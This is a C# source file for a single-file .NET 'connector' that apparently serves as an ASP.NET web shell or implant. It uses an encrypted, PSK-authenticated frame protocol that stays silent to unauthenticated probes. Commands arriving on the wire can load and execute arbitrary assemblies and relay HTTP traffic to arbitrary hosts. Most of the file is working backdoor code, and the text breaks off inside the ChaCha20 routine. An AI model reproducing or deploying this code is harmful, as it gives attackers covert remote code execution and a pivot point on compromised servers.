using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

/// <summary>
/// NoOne Single-File .NET Connector (NNEP/1.0 + P0 Dynamic Plugin Engine).
/// Targets .NET Framework 3.5 (C# 3.0 / CLR 2.0) and runs unmodified on
/// .NET Framework 3.5+, ASP.NET, Mono, and .NET Core / .NET 6-9 via Assembly.Load.
/// On .NET Core / .NET 6-9+, dynamically uses collectible AssemblyLoadContext for plugin GC reclamation.
/// </summary>
public sealed class NoOneConnector
{
    private const string CfgPluginPubKey = "";

    public const int HeaderSize = 15;
    public const int TagSize = 16;
    public const int MinFrameSize = HeaderSize + TagSize;
    public const byte ProtocolVer = 1;
    public const byte FlagResponse = 0x01;

    public const int MaxPayloadBytes = 262144;
    public const int MaxCachedPlugins = 16;
    public const int MaxCacheBytes = 2097152;
    public const int MaxResultBytes = 4194304;
    public const int MaxErrorDetail = 512;

    private static readonly Type AlcType = DetectAssemblyLoadContext();
    private static readonly MethodInfo AlcLoadFromStream =
        AlcType != null ? AlcType.GetMethod("LoadFromStream", new Type[] { typeof(Stream) }) : null;
    private static readonly MethodInfo AlcUnload =
        AlcType != null ? AlcType.GetMethod("Unload", Type.EmptyTypes) : null;
    private static int _alcSeq;

    private sealed class PluginEntry
    {
        public string Id;
        public string Ver;
        public byte[] Sha256;
        public object Instance;
        public object Alc;
        public int SizeBytes;
        public int Hits;
        public LinkedListNode<string> LruNode;
    }

    private readonly byte[] _magic;
    private readonly byte[] _encKey;
    private readonly byte[] _macKey;
    private readonly RandomNumberGenerator _rng;
    private readonly object _cacheLock = new object();
    private readonly Dictionary<string, PluginEntry> _cache = new Dictionary<string, PluginEntry>();
    private readonly LinkedList<string> _lru = new LinkedList<string>();
    private int _cacheBytes;

    private readonly object installedCollector;

    public NoOneConnector(byte[] psk, object collector) : this(psk)
    {
        if (collector == null) throw new ArgumentNullException("collector");
        installedCollector = collector;
    }

    public NoOneConnector(byte[] psk)
    {
        if (psk == null || psk.Length != 32)
        {
            throw new ArgumentException("PSK must be 32 bytes.", "psk");
        }
        byte[] prefix = Encoding.ASCII.GetBytes("NNEP-TAG");
        byte[] tagInput = new byte[prefix.Length + psk.Length];
        Buffer.BlockCopy(prefix, 0, tagInput, 0, prefix.Length);
        Buffer.BlockCopy(psk, 0, tagInput, prefix.Length, psk.Length);
        byte[] h = Sha256(tagInput);
        _magic = new byte[] { h[0], h[1] };
        _encKey = HmacSha256(psk, Encoding.ASCII.GetBytes("NNEP-ENC"));
        _macKey = HmacSha256(psk, Encoding.ASCII.GetBytes("NNEP-MAC"));
        _rng = RandomNumberGenerator.Create();
    }

    private static Type DetectAssemblyLoadContext()
    {
        try
        {
            Type t = Type.GetType("System.Runtime.Loader.AssemblyLoadContext");
            if (t == null)
            {
                t = Type.GetType("System.Runtime.Loader.AssemblyLoadContext, System.Runtime.Loader");
            }
            if (t != null)
            {
                ConstructorInfo ctor = t.GetConstructor(new Type[] { typeof(string), typeof(bool) });
                if (ctor != null)
                {
                    return t;
                }
            }
        }
        catch
        {
        }
        return null;
    }

    /// <summary>
    /// Reflection-free invocation bridge compatible with Assembly.Load(bytes).CreateInstance("NoOneConnector"):
    /// ctx[0] = byte[] inboundWireFrame
    /// ctx[1] = byte[][] outboundHolder (outboundHolder[0] receives response bytes, or null)
    /// ctx[2] = int optionalNowUnixSec (may be null)
    /// </summary>
    public override bool Equals(object obj)
    {
        if (object.ReferenceEquals(this, obj))
        {
            return true;
        }
        object[] ctx = obj as object[];
        if (ctx == null || ctx.Length < 2)
        {
            return false;
        }
        byte[] wire = ctx[0] as byte[];
        byte[][] outHolder = ctx[1] as byte[][];
        if (wire == null || outHolder == null || outHolder.Length < 1)
        {
            return false;
        }
        int nowSec = 0;
        if (ctx.Length >= 3 && ctx[2] is int)
        {
            nowSec = (int)ctx[2];
        }
        try
        {
            byte[] resp = HandleInboundFrame(wire, nowSec);
            outHolder[0] = resp;
            return resp != null;
        }
        catch
        {
            outHolder[0] = null;
            return false;
        }
    }

    public override int GetHashCode()
    {
        return (_magic[0] << 8) | _magic[1];
    }

    // ==================== 1. Frame Engine ====================

    public byte[] HandleInboundFrame(byte[] wire, int nowUnixSec)
    {
        if (wire == null || wire.Length < MinFrameSize
            || wire[0] != _magic[0] || wire[1] != _magic[1])
        {
            return null;
        }
        int ver = (wire[2] >> 4) & 0x0f;
        int flags = wire[2] & 0x0f;
        if (ver != ProtocolVer || (flags & FlagResponse) != 0)
        {
            return null;
        }

        uint reqTs = ReadBE32(wire, 3);
        if (nowUnixSec != 0)
        {
            long diff = (long)(uint)nowUnixSec - (long)reqTs;
            if (diff < 0) diff = -diff;
            if (diff > 300) return null;
        }

        int ctEnd = wire.Length - TagSize;
        byte[] wantTag = HmacSha256(_macKey, wire, 0, ctEnd);
        int tagDiff = 0;
        for (int i = 0; i < TagSize; i++)
        {
            tagDiff |= wire[ctEnd + i] ^ wantTag[i];
        }
        if (tagDiff != 0)
        {
            return null;
        }

        byte[] reqNonce = new byte[12];
        Buffer.BlockCopy(wire, 3, reqNonce, 0, 12);
        byte[] ct = new byte[ctEnd - HeaderSize];
        Buffer.BlockCopy(wire, HeaderSize, ct, 0, ct.Length);
        byte[] plain = ChaCha20Xor(_encKey, 1u, reqNonce, ct);

        Dictionary<string, byte[]> req = DecodeKV(plain);
        if (req == null)
        {
            return null;
        }

        Dictionary<string, byte[]> resp;
        try
        {
            resp = Dispatch(req);
        }
        catch (Exception ex)
        {
            resp = ErrorResp(RuntimeLabel(), "exec_failed", installedCollector == null ? DescribeException(ex) : null);
        }

        byte[] respPlain = EncodeKV(resp);
        uint respTs = (nowUnixSec != 0) ? (uint)nowUnixSec : reqTs;
        byte[] respNonce = new byte[12];
        WriteBE32(respNonce, 0, respTs);
        byte[] rnd = new byte[8];
        _rng.GetBytes(rnd);
        Buffer.BlockCopy(rnd, 0, respNonce, 4, 8);

        byte[] respCt = ChaCha20Xor(_encKey, 1u, respNonce, respPlain);
        byte[] frame = new byte[HeaderSize + respCt.Length + TagSize];
        frame[0] = _magic[0];
        frame[1] = _magic[1];
        frame[2] = (byte)((ProtocolVer << 4) | FlagResponse);
        Buffer.BlockCopy(respNonce, 0, frame, 3, 12);
        Buffer.BlockCopy(respCt, 0, frame, HeaderSize, respCt.Length);

        byte[] respTag = HmacSha256(_macKey, frame, 0, HeaderSize + respCt.Length);
        Buffer.BlockCopy(respTag, 0, frame, HeaderSize + respCt.Length, TagSize);
        return frame;
    }

    private static string RuntimeLabel()
    {
        return "dotnet " + Environment.Version.ToString();
    }

    private Dictionary<string, byte[]> Dispatch(Dictionary<string, byte[]> req)
    {
        string op = GetStr(req, "op");
        string rtStr = RuntimeLabel();
        byte[] runtime = Encoding.UTF8.GetBytes(rtStr);

        if (op == "ping")
        {
            Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
            resp["status"] = Encoding.ASCII.GetBytes("ok");
            resp["pong"] = Encoding.ASCII.GetBytes("1");
            resp["runtime"] = runtime;
            return resp;
        }
        if (op == "echo")
        {
            Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
            resp["status"] = Encoding.ASCII.GetBytes("ok");
            resp["runtime"] = runtime;
            byte[] data;
            if (req.TryGetValue("data", out data) && data != null)
            {
                resp["data"] = data;
            }
            return resp;
        }
        if (installedCollector != null)
        {
            if (op != "plugin_exec" || GetStr(req, "plugin_id") != "diag.sys_info" || GetStr(req, "plugin_ver") != "1.0.0"
                || req.Count != (req.ContainsKey("args") ? 4 : 3)) return ErrorResp(rtStr, "operation_denied", null);
            var args = req.ContainsKey("args") ? DecodeKV(req["args"]) : new Dictionary<string, byte[]>();
            if (args == null) return ErrorResp(rtStr, "invalid_payload", null);
            var output = new Dictionary<string, byte[]>();
            var elapsed = Stopwatch.StartNew();
            if (!installedCollector.Equals(new object[] { "exec", args, output })) return ErrorResp(rtStr, "exec_failed", null);
            byte[] result = EncodeKV(output);
            if (result.Length > MaxResultBytes) return ErrorResp(rtStr, "result_too_large", null);
            return new Dictionary<string, byte[]> {
                { "status", Encoding.ASCII.GetBytes("ok") }, { "runtime", runtime }, { "result", result },
                { "plugin_id", req["plugin_id"] }, { "plugin_ver", req["plugin_ver"] }, { "cache_hit", Encoding.ASCII.GetBytes("0") },
                { "duration_ms", Encoding.ASCII.GetBytes(elapsed.ElapsedMilliseconds.ToString()) }
            };
        }
        if (op == "relay")
        {
            return HandleRelay(req, rtStr);
        }
        if (op == "plugin_load")
        {
            return HandlePluginLoad(req, rtStr);
        }
        if (op == "plugin_exec")
        {
            return HandlePluginExec(req, rtStr);
        }
        if (op == "plugin_list")
        {
            return HandlePluginList(rtStr);
        }
        if (op == "plugin_unload")
        {
            return HandlePluginUnload(req, rtStr);
        }
        return ErrorResp(rtStr, "unknown_op", null);
    }

    // ==================== 2. Real Blind HTTP Relay ====================

    private Dictionary<string, byte[]> HandleRelay(Dictionary<string, byte[]> req, string runtime)
    {
        byte[] inner;
        int len = (req.TryGetValue("frame", out inner) && inner != null) ? inner.Length : 0;
        string target = GetStr(req, "target");
        if (string.IsNullOrEmpty(target))
        {
            Dictionary<string, byte[]> r = new Dictionary<string, byte[]>();
            r["status"] = Encoding.ASCII.GetBytes("ok");
            r["forwarded_bytes"] = Encoding.ASCII.GetBytes(len.ToString());
            return r;
        }
        if (!target.StartsWith("http://") && !target.StartsWith("https://"))
        {
            return ErrorResp(runtime, "invalid_target", "target must start with http:// or https://");
        }
        int timeoutMs = 5000;
        int parsed;
        if (int.TryParse(GetStr(req, "timeout_ms"), out parsed) && parsed >= 500 && parsed <= 30000)
        {
            timeoutMs = parsed;
        }
        try
        {
            HttpWebRequest httpReq = (HttpWebRequest)WebRequest.Create(target);
            httpReq.Method = "POST";
            httpReq.ContentType = "application/octet-stream";
            httpReq.Timeout = timeoutMs;
            httpReq.ReadWriteTimeout = timeoutMs;
            httpReq.ContentLength = len;
            using (Stream reqStream = httpReq.GetRequestStream())
            {
                if (inner != null && len > 0) reqStream.Write(inner, 0, len);
            }
            int statusCode = 200;
            byte[] respBytes;
            HttpWebResponse httpResp = null;
            try
            {
                httpResp = (HttpWebResponse)httpReq.GetResponse();
            }
            catch (WebException wex)
            {
                httpResp = wex.Response as HttpWebResponse;
                if (httpResp == null) throw;
            }
            using (httpResp)
            {
                statusCode = (int)httpResp.StatusCode;
                using (Stream rs = httpResp.GetResponseStream())
                using (MemoryStream ms = new MemoryStream())
                {
                    if (rs != null)
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = rs.Read(buf, 0, buf.Length)) > 0)
                        {
                            if (ms.Length + n > MaxResultBytes) return ErrorResp(runtime, "result_too_large", "relay response exceeds limit");
                            ms.Write(buf, 0, n);
                        }
                    }
                    respBytes = ms.ToArray();
                }
            }
            Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
            resp["status"] = Encoding.ASCII.GetBytes("ok");
            resp["forwarded_bytes"] = Encoding.ASCII.GetBytes(len.ToString());
            resp["http_status"] = Encoding.ASCII.GetBytes(statusCode.ToString());
            resp["frame"] = respBytes;
            return resp;
        }
        catch (Exception ex)
        {
            return ErrorResp(runtime, "relay_failed", DescribeException(ex));
        }
    }

    // ==================== 3. P0 Dynamic Plugin Engine ====================

    private Dictionary<string, byte[]> HandlePluginLoad(Dictionary<string, byte[]> req, string runtime)
    {
        string id = GetStr(req, "plugin_id");
        if (!IsValidPluginId(id))
        {
            return ErrorResp(runtime, "invalid_plugin_id", "plugin_id must match [A-Za-z0-9._-]{1,64}");
        }
        string ver = GetStr(req, "plugin_ver");
        if (!IsValidPluginVer(ver))
        {
            return ErrorResp(runtime, "invalid_plugin_ver", "plugin_ver must match [A-Za-z0-9._+-]{1,32}");
        }
        byte[] payload;
        if (!req.TryGetValue("payload", out payload) || payload == null || payload.Length == 0)
        {
            return ErrorResp(runtime, "invalid_payload", "missing payload");
        }
        if (payload.Length > MaxPayloadBytes)
        {
            return ErrorResp(runtime, "payload_too_large", "payload exceeds " + MaxPayloadBytes + " bytes");
        }
        if (CfgPluginPubKey.Length > 0 && !req.ContainsKey("sig"))
        {
            return ErrorResp(runtime, "sig_required", "plugin signature required");
        }
        byte[] actualSha = Sha256(payload);
        byte[] expectSha;
        if (req.TryGetValue("sha256", out expectSha) && expectSha != null)
        {
            if (expectSha.Length != 32)
            {
                return ErrorResp(runtime, "invalid_payload", "sha256 must be 32 bytes");
            }
            if (!ConstantTimeEquals(actualSha, expectSha))
            {
                return ErrorResp(runtime, "digest_mismatch", "payload sha256 mismatch");
            }
        }

        lock (_cacheLock)
        {
            PluginEntry existing;
            if (_cache.TryGetValue(id, out existing) && existing.Ver == ver && ConstantTimeEquals(existing.Sha256, actualSha))
            {
                TouchLruLocked(existing);
                Dictionary<string, byte[]> r = new Dictionary<string, byte[]>();
                r["status"] = Encoding.ASCII.GetBytes("ok");
                r["runtime"] = Encoding.UTF8.GetBytes(runtime);
                r["plugin_id"] = Encoding.ASCII.GetBytes(id);
                r["plugin_ver"] = Encoding.ASCII.GetBytes(ver);
                r["already_loaded"] = Encoding.ASCII.GetBytes("1");
                return r;
            }
        }

        string entryName = GetStr(req, "entry");
        PluginEntry loaded;
        try
        {
            loaded = InstantiatePlugin(id, ver, actualSha, payload, entryName);
        }
        catch (Exception ex)
        {
            return ErrorResp(runtime, "load_failed", DescribeException(ex));
        }

        List<string> evicted = new List<string>();
        List<PluginEntry> toDispose = new List<PluginEntry>();
        lock (_cacheLock)
        {
            PutCacheEntryLocked(loaded, evicted, toDispose);
        }
        DisposeEntries(toDispose);

        Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
        resp["status"] = Encoding.ASCII.GetBytes("ok");
        resp["runtime"] = Encoding.UTF8.GetBytes(runtime);
        resp["plugin_id"] = Encoding.ASCII.GetBytes(id);
        resp["plugin_ver"] = Encoding.ASCII.GetBytes(ver);
        resp["already_loaded"] = Encoding.ASCII.GetBytes("0");
        if (evicted.Count > 0)
        {
            resp["evicted"] = Encoding.ASCII.GetBytes(string.Join(",", evicted.ToArray()));
        }
        return resp;
    }

    private Dictionary<string, byte[]> HandlePluginExec(Dictionary<string, byte[]> req, string runtime)
    {
        string id = GetStr(req, "plugin_id");
        string ver = GetStr(req, "plugin_ver");
        string entryName = GetStr(req, "entry");
        bool wantCache = GetStr(req, "cache") == "1";

        byte[] payload;
        req.TryGetValue("payload", out payload);

        Dictionary<string, byte[]> args = new Dictionary<string, byte[]>();
        byte[] rawArgs;
        if (req.TryGetValue("args", out rawArgs) && rawArgs != null && rawArgs.Length > 0)
        {
            args = DecodeKV(rawArgs);
            if (args == null)
            {
                return ErrorResp(runtime, "invalid_payload", "malformed args KV");
            }
        }

        PluginEntry entry = null;
        bool cacheHit = false;
        bool ephemeral = false;

        if (payload != null && payload.Length > 0)
        {
            if (payload.Length > MaxPayloadBytes)
            {
                return ErrorResp(runtime, "payload_too_large", "payload exceeds " + MaxPayloadBytes + " bytes");
            }
            if (CfgPluginPubKey.Length > 0 && !req.ContainsKey("sig"))
            {
                return ErrorResp(runtime, "sig_required", "plugin signature required");
            }
            if (wantCache)
            {
                if (!IsValidPluginId(id)) return ErrorResp(runtime, "invalid_plugin_id", "plugin_id required when cache=1");
                if (!IsValidPluginVer(ver)) return ErrorResp(runtime, "invalid_plugin_ver", "plugin_ver required when cache=1");
            }
            else if (id.Length > 0 && !IsValidPluginId(id))
            {
                return ErrorResp(runtime, "invalid_plugin_id", "invalid plugin_id");
            }

            byte[] actualSha = Sha256(payload);
            byte[] expectSha;
            if (req.TryGetValue("sha256", out expectSha) && expectSha != null)
            {
                if (expectSha.Length != 32) return ErrorResp(runtime, "invalid_payload", "sha256 must be 32 bytes");
                if (!ConstantTimeEquals(actualSha, expectSha)) return ErrorResp(runtime, "digest_mismatch", "payload sha256 mismatch");
            }

            if (wantCache)
            {
                lock (_cacheLock)
                {
                    PluginEntry existing;
                    if (_cache.TryGetValue(id, out existing) && existing.Ver == ver && ConstantTimeEquals(existing.Sha256, actualSha))
                    {
                        TouchLruLocked(existing);
                        existing.Hits++;
                        entry = existing;
                        cacheHit = true;
                    }
                }
                if (entry == null)
                {
                    try
                    {
                        entry = InstantiatePlugin(id, ver, actualSha, payload, entryName);
                    }
                    catch (Exception ex)
                    {
                        return ErrorResp(runtime, "load_failed", DescribeException(ex));
                    }
                    List<string> evicted = new List<string>();
                    List<PluginEntry> toDispose = new List<PluginEntry>();
                    lock (_cacheLock)
                    {
                        PutCacheEntryLocked(entry, evicted, toDispose);
                    }
                    DisposeEntries(toDispose);
                }
            }
            else
            {
                try
                {
                    entry = InstantiatePlugin(id, ver, actualSha, payload, entryName);
                }
                catch (Exception ex)
                {
                    return ErrorResp(runtime, "load_failed", DescribeException(ex));
                }
                ephemeral = true;
            }
        }
        else
        {
            if (!IsValidPluginId(id))
            {
                return ErrorResp(runtime, "invalid_plugin_id", "plugin_id required when payload is absent");
            }
            lock (_cacheLock)
            {
                if (!_cache.TryGetValue(id, out entry))
                {
                    return ErrorResp(runtime, "plugin_not_found", "plugin not cached: " + id);
                }
                if (ver.Length > 0 && entry.Ver != ver)
                {
                    return ErrorResp(runtime, "plugin_version_mismatch", "cached=" + entry.Ver + " requested=" + ver);
                }
                TouchLruLocked(entry);
                entry.Hits++;
            }
            cacheHit = true;
        }

        Dictionary<string, byte[]> outMap = new Dictionary<string, byte[]>();
        Stopwatch sw = Stopwatch.StartNew();
        bool ok;
        try
        {
            ok = entry.Instance.Equals(new object[] { "exec", args, outMap });
        }
        catch (Exception ex)
        {
            if (ephemeral) DisposeEntry(entry);
            return ErrorResp(runtime, "exec_failed", DescribeException(ex));
        }
        sw.Stop();
        if (ephemeral)
        {
            DisposeEntry(entry);
        }

        if (!ok)
        {
            return ErrorResp(runtime, "abi_mismatch", "plugin Equals(exec) returned false");
        }

        byte[] encodedResult = EncodeKV(outMap);
        if (encodedResult.Length > MaxResultBytes)
        {
            return ErrorResp(runtime, "result_too_large", "result exceeds " + MaxResultBytes + " bytes");
        }

        Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
        resp["status"] = Encoding.ASCII.GetBytes("ok");
        resp["runtime"] = Encoding.UTF8.GetBytes(runtime);
        if (!string.IsNullOrEmpty(entry.Id)) resp["plugin_id"] = Encoding.ASCII.GetBytes(entry.Id);
        if (!string.IsNullOrEmpty(entry.Ver)) resp["plugin_ver"] = Encoding.ASCII.GetBytes(entry.Ver);
        resp["cache_hit"] = Encoding.ASCII.GetBytes(cacheHit ? "1" : "0");
        resp["duration_ms"] = Encoding.ASCII.GetBytes(sw.ElapsedMilliseconds.ToString());
        resp["result"] = encodedResult;
        return resp;
    }

    private Dictionary<string, byte[]> HandlePluginList(string runtime)
    {
        StringBuilder tsv = new StringBuilder();
        int count;
        int totalBytes;
        lock (_cacheLock)
        {
            count = _lru.Count;
            totalBytes = _cacheBytes;
            LinkedListNode<string> node = _lru.Last;
            while (node != null)
            {
                PluginEntry e;
                if (_cache.TryGetValue(node.Value, out e))
                {
                    if (tsv.Length > 0) tsv.Append('\n');
                    tsv.Append(e.Id).Append('\t')
                       .Append(e.Ver).Append('\t')
                       .Append(e.SizeBytes).Append('\t')
                       .Append(e.Hits).Append('\t')
                       .Append(HexEncode(e.Sha256));
                }
                node = node.Previous;
            }
        }
        Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
        resp["status"] = Encoding.ASCII.GetBytes("ok");
        resp["runtime"] = Encoding.UTF8.GetBytes(runtime);
        resp["cache_mode"] = Encoding.ASCII.GetBytes(AlcType != null ? "collectible_alc" : "appdomain_mem");
        resp["cache_count"] = Encoding.ASCII.GetBytes(count.ToString());
        resp["cache_cap"] = Encoding.ASCII.GetBytes(MaxCachedPlugins.ToString());
        resp["cache_bytes"] = Encoding.ASCII.GetBytes(totalBytes.ToString());
        resp["cache_max_bytes"] = Encoding.ASCII.GetBytes(MaxCacheBytes.ToString());
        resp["max_payload_bytes"] = Encoding.ASCII.GetBytes(MaxPayloadBytes.ToString());
        resp["plugins"] = Encoding.UTF8.GetBytes(tsv.ToString());
        return resp;
    }

    private Dictionary<string, byte[]> HandlePluginUnload(Dictionary<string, byte[]> req, string runtime)
    {
        string id = GetStr(req, "plugin_id");
        if (id != "*" && !IsValidPluginId(id))
        {
            return ErrorResp(runtime, "invalid_plugin_id", "plugin_id must be valid id or *");
        }
        List<PluginEntry> toDispose = new List<PluginEntry>();
        int unloaded = 0;
        lock (_cacheLock)
        {
            if (id == "*")
            {
                unloaded = _cache.Count;
                foreach (PluginEntry e in _cache.Values)
                {
                    toDispose.Add(e);
                }
                _cache.Clear();
                _lru.Clear();
                _cacheBytes = 0;
            }
            else
            {
                PluginEntry e;
                if (_cache.TryGetValue(id, out e))
                {
                    _cache.Remove(id);
                    if (e.LruNode != null) _lru.Remove(e.LruNode);
                    _cacheBytes -= e.SizeBytes;
                    if (_cacheBytes < 0) _cacheBytes = 0;
                    toDispose.Add(e);
                    unloaded = 1;
                }
            }
        }
        DisposeEntries(toDispose);

        Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
        resp["status"] = Encoding.ASCII.GetBytes("ok");
        resp["runtime"] = Encoding.UTF8.GetBytes(runtime);
        resp["unloaded"] = Encoding.ASCII.GetBytes(unloaded.ToString());
        return resp;
    }

    private static PluginEntry InstantiatePlugin(string id, string ver, byte[] sha, byte[] payload, string entryName)
    {
        object alc = null;
        Assembly asm;
        if (AlcType != null && AlcLoadFromStream != null)
        {
            int seq = Interlocked.Increment(ref _alcSeq);
            alc = Activator.CreateInstance(AlcType, new object[] { "noone-" + id + "-" + seq, true });
            try
            {
                using (MemoryStream ms = new MemoryStream(payload))
                {
                    asm = (Assembly)AlcLoadFromStream.Invoke(alc, new object[] { ms });
                }
            }
            catch
            {
                UnloadAlc(alc);
                throw;
            }
        }
        else
        {
            asm = Assembly.Load(payload);
        }

        object instance = null;
        try
        {
            if (!string.IsNullOrEmpty(entryName))
            {
                instance = asm.CreateInstance(entryName);
            }
            if (instance == null)
            {
                instance = asm.CreateInstance("NoOnePlugin");
            }
            if (instance == null)
            {
                Type[] types = asm.GetExportedTypes();
                for (int i = 0; i < types.Length; i++)
                {
                    Type t = types[i];
                    if (t.IsAbstract || !t.IsClass) continue;
                    if (t.GetConstructor(Type.EmptyTypes) == null) continue;
                    MethodInfo eq = t.GetMethod("Equals", new Type[] { typeof(object) });
                    if (eq != null && eq.DeclaringType == t)
                    {
                        instance = Activator.CreateInstance(t);
                        break;
                    }
                }
            }
            if (instance == null)
            {
                throw new InvalidOperationException("no valid plugin entry class found in assembly");
            }
        }
        catch
        {
            UnloadAlc(alc);
            throw;
        }

        PluginEntry entry = new PluginEntry();
        entry.Id = id;
        entry.Ver = ver;
        entry.Sha256 = sha;
        entry.Instance = instance;
        entry.Alc = alc;
        entry.SizeBytes = payload.Length;
        entry.Hits = 0;
        return entry;
    }

    private void PutCacheEntryLocked(PluginEntry entry, List<string> evicted, List<PluginEntry> toDispose)
    {
        PluginEntry old;
        if (_cache.TryGetValue(entry.Id, out old))
        {
            _cache.Remove(entry.Id);
            if (old.LruNode != null) _lru.Remove(old.LruNode);
            _cacheBytes -= old.SizeBytes;
            if (_cacheBytes < 0) _cacheBytes = 0;
            toDispose.Add(old);
        }
        while (_lru.Count > 0 && (_lru.Count >= MaxCachedPlugins || _cacheBytes + entry.SizeBytes > MaxCacheBytes))
        {
            LinkedListNode<string> first = _lru.First;
            string oldestId = first.Value;
            _lru.RemoveFirst();
            PluginEntry ev;
            if (_cache.TryGetValue(oldestId, out ev))
            {
                _cache.Remove(oldestId);
                _cacheBytes -= ev.SizeBytes;
                if (_cacheBytes < 0) _cacheBytes = 0;
                evicted.Add(oldestId);
                toDispose.Add(ev);
            }
        }
        entry.LruNode = _lru.AddLast(entry.Id);
        _cache[entry.Id] = entry;
        _cacheBytes += entry.SizeBytes;
    }

    private void TouchLruLocked(PluginEntry entry)
    {
        if (entry.LruNode != null)
        {
            _lru.Remove(entry.LruNode);
            entry.LruNode = _lru.AddLast(entry.Id);
        }
    }

    private static void DisposeEntries(List<PluginEntry> entries)
    {
        for (int i = 0; i < entries.Count; i++)
        {
            DisposeEntry(entries[i]);
        }
    }

    private static void DisposeEntry(PluginEntry entry)
    {
        if (entry == null) return;
        object inst = entry.Instance;
        object alc = entry.Alc;
        entry.Instance = null;
        entry.Alc = null;
        if (inst != null)
        {
            try { inst.Equals(new object[] { "close" }); } catch { }
        }
        UnloadAlc(alc);
    }

    private static void UnloadAlc(object alc)
    {
        if (alc != null && AlcUnload != null)
        {
            try { AlcUnload.Invoke(alc, null); } catch { }
        }
    }

    private static Dictionary<string, byte[]> ErrorResp(string runtime, string code, string detail)
    {
        Dictionary<string, byte[]> resp = new Dictionary<string, byte[]>();
        resp["status"] = Encoding.ASCII.GetBytes("error");
        resp["error"] = Encoding.ASCII.GetBytes(code);
        resp["runtime"] = Encoding.UTF8.GetBytes(runtime);
        if (!string.IsNullOrEmpty(detail))
        {
            byte[] db = Encoding.UTF8.GetBytes(detail);
            if (db.Length > MaxErrorDetail)
            {
                byte[] cut = new byte[MaxErrorDetail];
                Buffer.BlockCopy(db, 0, cut, 0, MaxErrorDetail);
                db = cut;
            }
            resp["error_detail"] = db;
        }
        return resp;
    }

    private static string DescribeException(Exception ex)
    {
        if (ex == null) return "unknown error";
        if (ex is TargetInvocationException && ex.InnerException != null)
        {
            ex = ex.InnerException;
        }
        return string.IsNullOrEmpty(ex.Message) ? ex.GetType().FullName : (ex.GetType().Name + ": " + ex.Message);
    }

    private static string GetStr(Dictionary<string, byte[]> map, string key)
    {
        byte[] v;
        if (map.TryGetValue(key, out v) && v != null)
        {
            return Encoding.UTF8.GetString(v);
        }
        return "";
    }

    private static bool IsValidPluginId(string s)
    {
        if (string.IsNullOrEmpty(s) || s.Length > 64) return false;
        for (int i = 0; i < s.Length; i++)
        {
            char c = s[i];
            if (!((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-'))
                return false;
        }
        return true;
    }

    private static bool IsValidPluginVer(string s)
    {
        if (string.IsNullOrEmpty(s) || s.Length > 32) return false;
        for (int i = 0; i < s.Length; i++)
        {
            char c = s[i];
            if (!((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '+' || c == '-'))
                return false;
        }
        return true;
    }

    private static bool ConstantTimeEquals(byte[] a, byte[] b)
    {
        if (a == null || b == null || a.Length != b.Length) return false;
        int diff = 0;
        for (int i = 0; i < a.Length; i++) diff |= a[i] ^ b[i];
        return diff == 0;
    }

    // ==================== 3. Minimal Binary KV Codec ====================

    public static byte[] EncodeKV(Dictionary<string, byte[]> map)
    {
        using (MemoryStream ms = new MemoryStream())
        {
            foreach (KeyValuePair<string, byte[]> kv in map)
            {
                byte[] k = Encoding.UTF8.GetBytes(kv.Key);
                byte[] v = kv.Value ?? new byte[0];
                ms.WriteByte((byte)((k.Length >> 8) & 0xff));
                ms.WriteByte((byte)(k.Length & 0xff));
                ms.Write(k, 0, k.Length);
                ms.WriteByte((byte)((v.Length >> 24) & 0xff));
                ms.WriteByte((byte)((v.Length >> 16) & 0xff));
                ms.WriteByte((byte)((v.Length >> 8) & 0xff));
                ms.WriteByte((byte)(v.Length & 0xff));
                ms.Write(v, 0, v.Length);
            }
            return ms.ToArray();
        }
    }

    public static Dictionary<string, byte[]> DecodeKV(byte[] data)
    {
        Dictionary<string, byte[]> map = new Dictionary<string, byte[]>();
        int off = 0;
        int len = data.Length;
        while (off < len)
        {
            if (len - off < 2) return null;
            int kLen = (data[off] << 8) | data[off + 1];
            off += 2;
            if (len - off < kLen + 4) return null;
            string key = Encoding.UTF8.GetString(data, off, kLen);
            off += kLen;
            uint vLen = ReadBE32(data, off);
            off += 4;
            if (vLen > (uint)(len - off)) return null;
            byte[] val = new byte[vLen];
            Buffer.BlockCopy(data, off, val, 0, (int)vLen);
            off += (int)vLen;
            map[key] = val;
        }
        return map;
    }

    // ==================== 4. SHA-256, HMAC-SHA256 & ChaCha20 ====================

    private static byte[] Sha256(byte[] data)
    {
        using (SHA256 sha = SHA256.Create())
        {
            return sha.ComputeHash(data);
        }
    }

    private static byte[] HmacSha256(byte[] key, byte[] data)
    {
        return HmacSha256(key, data, 0, data.Length);
    }

    private static byte[] HmacSha256(byte[] key, byte[] data, int offset, int count)
    {
        using (HMACSHA256 hmac = new HMACSHA256(key))
        {
            return hmac.ComputeHash(data, offset, count);
        }
    }

    public static byte[] ChaCha20Xor(byte[] key, uint counter, byte[] nonce, byte[] src)
    {
        uint[] s = new uint[16];
        uint[] w = new uint[16];
        s[0] = 0x61707865u; s[1] = 0x3320646eu; s[2] = 0x79622d32u; s[3] = 0x6b206574u;
        for (int i = 0; i < 8; i++) s[4 + i] = ReadLE32(key, i * 4);
        s[13] = ReadLE32(nonce, 0);
        s[14] = ReadLE32(nonce, 4);
        s[15] = ReadLE32(nonce, 8);

        byte[] dst = new byte[src.Length];
        byte[] block = new byte[64];
        for (int off = 0; off < src.Length; off += 64)
        {
            s[12] = counter++;
            Array.Copy(s, w, 16);
            for (int r = 0; r < 10; r++)
            {
                QR(w, 0, 4, 8, 12);  QR(w, 1, 5, 9, 13);
                QR(w, 2, 6, 10, 14); QR(w, 3, 7, 11, 15);
                QR(w, 0, 5, 10, 15); QR(w, 1, 6, 11, 12);
                QR(w, 2, 7, 8, 13);  QR(w, 3, 4, 9, 14);
            }
            for (int i = 0; i < 16; i++) WriteLE32(block, i * 4, unchecked(w[i] + s[i]));
